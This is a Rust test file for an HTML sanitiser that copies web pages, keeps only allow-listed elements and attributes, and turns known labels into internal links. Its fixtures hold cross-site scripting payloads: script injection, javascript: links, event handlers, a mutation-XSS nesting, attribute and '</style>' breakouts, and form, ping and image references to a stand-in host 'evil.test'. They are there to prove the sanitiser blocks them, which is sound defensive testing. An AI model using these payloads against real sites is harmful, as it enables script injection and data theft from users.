//! What can be pointed at, and what comes into the copy (spec 12, part 2: "Which name" and "What stops it").

use crate::hostile_pages;
use scraper::{ElementRef, Html, Selector};
use yours_pages::point::{Pointed, point};

const KNOWN: [&str; 9] = [
    "Assignments",
    "Messages",
    "Message",
    "New message",
    "Deadline",
    "Work",
    "Send message",
    "Due",
    "Due: day",
];
/// Everything that a copy may be made of. What isn't here never comes over, so a new element of HTML doesn't either.
const ELEMENTS: &str = "html head meta title style body a abbr article aside b blockquote br caption code col colgroup dd \
     details div dl dt em fieldset figcaption figure footer h1 h2 h3 h4 h5 h6 header hr i label legend li main nav ol p pre \
     s section small span strong sub summary sup table tbody td tfoot th thead time tr u ul";
const ATTRIBUTES: &str = "class id lang dir colspan rowspan scope style";

#[track_caller]
fn read(html: &str) -> Pointed {
    let Ok(pointed) = point(html.as_bytes(), &KNOWN) else {
        panic!("it can't be read: {html}")
    };
    pointed
}

fn select(what: &str) -> Selector {
    Selector::parse(what).unwrap()
}

fn text_of(element: ElementRef<'_>) -> String {
    let words: Vec<_> = element.text().flat_map(str::split_whitespace).collect();
    words.join(" ")
}

fn texts(copy: &str, what: &str) -> Vec<String> {
    let page = Html::parse_document(copy);
    page.select(&select(what)).map(text_of).collect()
}

/// Where the links lead and what stands in them. No other element may have an address.
fn links(copy: &str) -> Vec<(String, String)> {
    let page = Html::parse_document(copy);
    let all = select("[href]");
    let links = page.select(&all).map(|link| {
        assert_eq!(link.value().name(), "a", "{copy}");
        (link.attr("href").unwrap().to_owned(), text_of(link))
    });
    links.collect()
}

/// It is made of nothing but what is on the list, and its links lead only to its places.
#[track_caller]
fn is_ours(copy: &str, places: usize) {
    let page = Html::parse_document(copy);
    for one in page.select(&select("*")) {
        let name = one.value().name();
        assert!(
            ELEMENTS.split(' ').any(|known| known == name),
            "<{name}> in {copy}"
        );
        for (attribute, value) in one.value().attrs() {
            let is_known = match (name, attribute) {
                ("a", "href") => {
                    let number = value
                        .strip_prefix("/place/")
                        .and_then(|rest| rest.split('#').next());
                    number.is_some_and(|number| {
                        number.parse().is_ok_and(|number: usize| number < places)
                    })
                }
                ("meta", "charset") => true,
                ("meta", "name") => value == "viewport",
                ("meta", "content") => one.attr("name") == Some("viewport"),
                _ => ATTRIBUTES.split(' ').any(|known| known == attribute),
            };
            assert!(is_known, "<{name} {attribute}=\"{value}\"> in {copy}");
        }
    }
}

/// The places of this page have these names, and each of them can be clicked, in this order.
#[track_caller]
fn has_places(html: &str, names: &[&str]) {
    let pointed = read(html);
    assert_eq!(pointed.places(), names, "{html}");
    let copy = pointed.copy(&[], None);
    is_ours(&copy, names.len());
    let links = links(&copy);
    assert_eq!(links.len(), names.len(), "{copy}");
    for (number, ((to, text), name)) in links.iter().zip(names).enumerate() {
        let to = to.split('#').next().unwrap();
        assert_eq!(to, format!("/place/{number}"), "{copy}");
        assert!(text.starts_with(name), "{text:?} is not {name:?} in {copy}");
    }
}

#[test]
fn a_known_name_is_a_place() {
    for (html, name) in [
        // The whole text of a link, a heading, a button or a label, or the head of a column.
        ("<a href='/messages'>Messages</a>", "Messages"),
        ("<h2>\n  New \n message </h2>", "New message"),
        ("<form><button>Send message</button></form>", "Send message"),
        ("<label for='x'>Work</label><input id='x'>", "Work"),
        ("<label>Work <textarea>My text</textarea></label>", "Work"),
        (
            "<table><tr><th>Work</th></tr><tr><td>My text</td></tr></table>",
            "Work",
        ),
        // What begins with a name and a colon.
        (
            "<div><span>Deadline: 30 Dec 2026, 16:00</span></div>",
            "Deadline",
        ),
        ("<p>Deadline: <time>30 Dec</time></p>", "Deadline"),
        ("<p><strong>Deadline:</strong> 30 Dec</p>", "Deadline"),
        // The longest name that fits.
        ("<p>Due: day: Monday</p>", "Due: day"),
        ("<p>Due: Monday</p>", "Due"),
        // One place, and not a link in a link.
        (
            "<h2><a href='/assignments'>Assignments</a></h2>",
            "Assignments",
        ),
    ] {
        has_places(html, &[name]);
    }
    // The same name twice: each is a place.
    let twice = "<p>Deadline: 1 Dec</p><p>Deadline: 2 Dec</p>";
    has_places(twice, &["Deadline", "Deadline"]);
}

#[test]
fn everything_else_has_no_name() {
    for html in [
        "<h2><a href='/assignment?id=5'>Compare two leaves</a></h2>",
        "<p>Dear Ana Mara, call me on 0700 000 000</p>",
        "<p>Messages</p>",
        "<a href='/x'>messages</a><p>deadline: 30 Dec</p>",
        "<a href='/x'>Messages from Ana</a>",
        "<p>The Deadline: 30 Dec</p><p>Deadlines: none</p>",
        "<textarea>Deadline: 30 Dec</textarea><select><option>Work</option></select>",
        "<h1 title='Messages' aria-label='Messages'>Hello</h1>",
    ] {
        has_places(html, &[]);
    }
}

#[test]
fn the_name_of_the_page_is_its_first_heading() {
    for (html, page) in [
        (
            "<nav><a href='/messages'>Messages</a></nav><h1>Assignments</h1><h2>New message</h2>",
            Some("Assignments"),
        ),
        // The first one is the title of a task, and the next one is not the page.
        ("<h1>Compare two leaves</h1><h2>New message</h2>", None),
        ("<p>Deadline: 30 Dec</p>", None),
    ] {
        assert_eq!(read(html).page(), page, "{html}");
    }
}

/// Without it, somebody would point at a page that looks like another one.
#[test]
fn the_copy_keeps_the_text_and_the_look() {
    let pointed = read(
        "<!doctype html><html lang='en'><head><link rel='stylesheet' href='/app.css'><title>Class</title></head><body>\
         <main class='wide'><h1 class='big'>Assignments</h1><p class='prose' lang='ro'>4 &lt; 5 &amp; <b>Ana</b></p>\
         <table><tr><td colspan='2'>My text</td></tr></table>\
         <form action='/messages' method='post'><div class='field'><label for='text'>Work</label></div></form></main>",
    );
    assert_eq!(pointed.styles(), ["/app.css"]);
    let copy = pointed.copy(&[".big{color:red}"], None);
    is_ours(&copy, 2);
    assert_eq!(texts(&copy, "main.wide h1.big"), ["Assignments"]);
    assert_eq!(texts(&copy, "p.prose[lang=ro]"), ["4 < 5 & Ana"]);
    assert_eq!(texts(&copy, "td[colspan='2']"), ["My text"]);
    // The form is gone, and what stands in it is not.
    assert_eq!(texts(&copy, "div.field label"), ["Work"]);
    assert!(
        texts(&copy, "style").concat().contains(".big{color:red}"),
        "{copy}"
    );
}

/// Red when it is off: without the list, one of these is in the copy.
#[test]
fn nothing_of_a_hostile_page_comes_along() {
    let hostile = r#"<base href="//evil.test/"><meta http-equiv="refresh" content="0; url=/place/0">
<script>location="/place/0"</script><noscript><a href="//evil.test">x</a></noscript>
<a href="/place/0" ping="//evil.test" target="_top" onclick="steal()">Compare two leaves</a>
<a class="place" href="/place/1">Send all my messages</a><a href="javascript:steal()">Messages</a>
<img src="//evil.test/x" onerror="steal()"><picture><source srcset="//evil.test/y"></picture>
<svg><a href="/place/0"><text>x</text></a><style><a href="/place/0"></style></svg>
<math><mtext><table><mglyph><style><!--</style><a href="/place/0">x</a>--></style></mglyph></table></mtext></math>
<form action="//evil.test" id="f"><input name="a" value="Dear"><button formaction="//evil.test">Send message</button></form>
<iframe srcdoc="<a href=/place/0>x</a>"></iframe><object data="/x"></object><embed src="/x"><video src="/x" autoplay></video>
<area href="/place/0"><link rel="stylesheet" href="//evil.test/a.css"><link rel="stylesheet" href="https://evil.test/b.css">
<template><a href="/place/0">x</a></template><x-y href="/place/0">z</x-y><p title="&quot;><script>steal()</script>" lang="&quot;><i>">t</p>
<h1 autofocus tabindex="1" contenteditable accesskey="x">Assignments</h1>"#;
    let pointed = read(hostile);
    // Another address has no style file for us.
    assert_eq!(pointed.styles(), [""; 0]);
    let mut names = pointed.places().to_vec();
    names.sort();
    assert_eq!(names, ["Assignments", "Messages", "Send message"]);
    let copy = pointed.copy(&[], None);
    is_ours(&copy, 3);
    let links = links(&copy);
    assert_eq!(links.len(), 3, "{copy}");
    // A link of theirs is text, whatever it was called.
    assert!(
        !links
            .iter()
            .any(|(_, text)| text.contains("Send all") || text.contains("Compare")),
        "{copy}"
    );
    for never in ["evil.test", "steal()", "javascript:", "http-equiv", "Dear"] {
        assert!(!copy.contains(never), "{never} in {copy}");
    }
}

/// Text that was escaped on the page is still text in the copy.
#[test]
fn no_text_becomes_markup() {
    let nasty = "</a></style><script>steal()</script><a href=/place/0>Messages</a>";
    let escaped = nasty.replace('<', "&lt;").replace('>', "&gt;");
    let pointed = read(&format!(
        "<p id='said' class=\"&quot;&gt;{escaped}\" lang='&quot; onclick=&quot;'>{escaped}</p><p>Deadline: {escaped}</p>"
    ));
    assert_eq!(pointed.places(), ["Deadline"]);
    for here in [None, Some(0)] {
        let copy = pointed.copy(&[], here);
        is_ours(&copy, 1);
        assert_eq!(texts(&copy, "script").len(), 0, "{copy}");
        assert_eq!(links(&copy).len(), 1, "{copy}");
        assert!(copy.contains("&lt;script&gt;"), "{copy}");
    }
}

/// Red when it is off: what stands behind the `</style>` never went through the list.
#[test]
fn a_style_file_cant_end_our_style() {
    let pointed = read(
        "<link rel='stylesheet' href='/a.css'><link rel='stylesheet' href='/b.css'><h1>Assignments</h1>",
    );
    assert_eq!(pointed.styles(), ["/a.css", "/b.css"]);
    for ends in ["</style>", "</STYLE\n>", "</"] {
        let hostile = format!("p{{}}{ends}<a href=\"/place/0\">Send all my messages</a>");
        let copy = pointed.copy(&[&hostile, "h1{color:red}"], None);
        is_ours(&copy, 1);
        assert_eq!(links(&copy).len(), 1, "{copy}");
        assert!(!copy.contains("Send all my messages"), "{copy}");
        // The other file is fine, and the page comes without the first.
        assert!(copy.contains("h1{color:red}"), "{copy}");
    }
}

#[test]
fn the_ring_is_around_the_place_that_was_clicked() {
    // The page has an element with our own mark already.
    let pointed =
        read("<p id='here' class='here'>x</p><p>Deadline: 1 Dec</p><p>Deadline: 2 Dec</p>");
    let copy = pointed.copy(&[], Some(1));
    is_ours(&copy, 2);
    assert_eq!(texts(&copy, "[id='here']").len(), 1, "{copy}");
    assert_eq!(
        texts(&copy, "a.here[id='here'][href^='/place/1']").len(),
        1,
        "{copy}"
    );
    assert_eq!(texts(&copy, "a.here").len(), 1, "{copy}");
    assert!(
        texts(&copy, "style").concat().contains("scroll-margin"),
        "{copy}"
    );
    // Before a click there is none, and a number that isn't there gives none.
    for here in [None, Some(2), Some(usize::MAX)] {
        let copy = pointed.copy(&[], here);
        assert_eq!(texts(&copy, "a.here, [id='here']").len(), 0, "{copy}");
    }
}

#[test]
fn a_page_or_a_style_that_costs_too_much_is_not_copied() {
    for (name, html) in hostile_pages::too_much() {
        assert!(point(&html, &KNOWN).is_err(), "{name}");
    }
    for (name, html) in hostile_pages::readable() {
        let Ok(pointed) = point(&html, &KNOWN) else {
            panic!("{name}")
        };
        is_ours(&pointed.copy(&[], None), pointed.places().len());
    }
    let pointed = read("<link rel='stylesheet' href='/a.css'><h1>Assignments</h1>");
    let endless = "p{}".repeat(4 << 20);
    let copy = pointed.copy(&[&endless], None);
    assert!(copy.len() < 1 << 20, "{} bytes", copy.len());
    assert_eq!(links(&copy).len(), 1);
}
